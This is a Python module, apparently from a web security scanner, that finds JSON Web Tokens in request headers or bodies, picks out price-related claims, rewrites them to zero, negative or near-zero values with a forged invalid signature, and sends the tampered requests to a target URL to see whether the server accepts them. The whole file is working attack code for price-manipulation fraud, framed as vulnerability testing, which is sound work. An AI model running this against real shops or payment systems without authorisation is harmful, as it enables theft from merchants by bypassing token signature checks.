# -*- coding: utf-8 -*-
"""
JWT claim tampering for price manipulation testing.
Detects price-related claims in JWT payloads and tests whether
the server validates signatures before trusting claim values.
"""

import base64
import json
import re

JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*")

PRICE_HIGH = re.compile(
    r"^(price|unit_price|base_price|final_price|sale_price|amount|total|"
    r"subtotal|grand_total|order_total|charge|payment_amount|cost|fee|rate)$",
    re.IGNORECASE,
)
PRICE_MED = re.compile(
    r"(price|amount|total|cost|fee|charge|payment|discount|coupon|"
    r"rebate|credit|currency)",
    re.IGNORECASE,
)


def find_jwts(authorization_header, body=""):
    """
    Extract JWT tokens from an Authorization: Bearer header and/or request body.
    Returns list of (location, token) tuples.
    """
    found = []
    if authorization_header:
        val = authorization_header.strip()
        if val.lower().startswith("bearer "):
            token = val[7:].strip()
            if JWT_RE.match(token):
                found.append(("Authorization", token))

    if body:
        for m in JWT_RE.finditer(body):
            found.append(("body", m.group(0)))

    return found


def decode_payload(token):
    """Decode and return the JWT payload dict, or None on failure."""
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return None
        payload_b64 = parts[1]
        padding = 4 - (len(payload_b64) % 4)
        if padding < 4:
            payload_b64 += "=" * padding
        payload_b64 = payload_b64.replace("-", "+").replace("_", "/")
        decoded = base64.b64decode(payload_b64)
        return json.loads(decoded)
    except Exception:
        return None


def tamper(token, claim_key, new_value):
    """
    Return a JWT with the specified claim replaced and an invalid signature.
    Returns None if the claim is not in the payload.
    """
    try:
        parts = token.split(".")
        payload = decode_payload(token)
        if payload is None or claim_key not in payload:
            return None
        payload[claim_key] = new_value
        encoded = base64.b64encode(json.dumps(payload).encode()).rstrip(b"=")
        encoded = encoded.replace(b"+", b"-").replace(b"/", b"_")
        return "%s.%s.TAMPERED_SIG" % (parts[0], encoded.decode())
    except Exception:
        return None


def price_claims(payload):
    """Return list of (key, value) for price-related claims in a JWT payload."""
    results = []
    if not payload:
        return results
    for k, v in payload.items():
        if PRICE_HIGH.match(str(k)) or PRICE_MED.search(str(k)):
            results.append((k, v))
    return results


def test_tamper(session, url, method, headers, body, authorization_header, timeout=15):
    """
    Full tamper test cycle.

    Finds JWTs, decodes payloads, identifies price claims, and tests each
    with invalid-signature tampered tokens.

    Returns list of finding dicts:
      {claim_key, original_value, injected_value, status, accepted(bool), detail}
    """
    findings = []
    jwts = find_jwts(authorization_header, body)

    if not jwts:
        return findings

    for location, token in jwts:
        payload = decode_payload(token)
        claims = price_claims(payload or {})

        if not claims:
            continue

        for claim_key, original_val in claims:
            for inject_val in [0, -1, 0.01]:
                tampered_token = tamper(token, claim_key, inject_val)
                if not tampered_token:
                    continue

                req_headers = dict(headers)
                req_body = body

                if location == "Authorization":
                    req_headers["Authorization"] = "Bearer " + tampered_token
                else:
                    req_body = body.replace(token, tampered_token)

                try:
                    resp = session.request(
                        method=method.upper(),
                        url=url,
                        data=req_body,
                        headers=req_headers,
                        timeout=timeout,
                        allow_redirects=False,
                    )
                    accepted = resp.status_code not in (401, 403)
                    findings.append({
                        "claim_key": claim_key,
                        "original_value": original_val,
                        "injected_value": inject_val,
                        "location": location,
                        "status": resp.status_code,
                        "accepted": accepted,
                        "detail": (
                            "JWT claim '%s' (was: %s) tampered to %s "
                            "with INVALID signature in %s. Server returned %d. "
                            "%s"
                            % (
                                claim_key,
                                repr(original_val),
                                repr(inject_val),
                                location,
                                resp.status_code,
                                "SERVER ACCEPTED -- signature not validated."
                                if accepted
                                else "Server correctly rejected with %d." % resp.status_code,
                            )
                        ),
                    })
                    if accepted:
                        break  # One successful tamper per claim is enough
                except Exception as e:
                    findings.append({
                        "claim_key": claim_key,
                        "original_value": original_val,
                        "injected_value": inject_val,
                        "location": location,
                        "status": -1,
                        "accepted": False,
                        "detail": "Request error: " + str(e),
                    })

    return findings
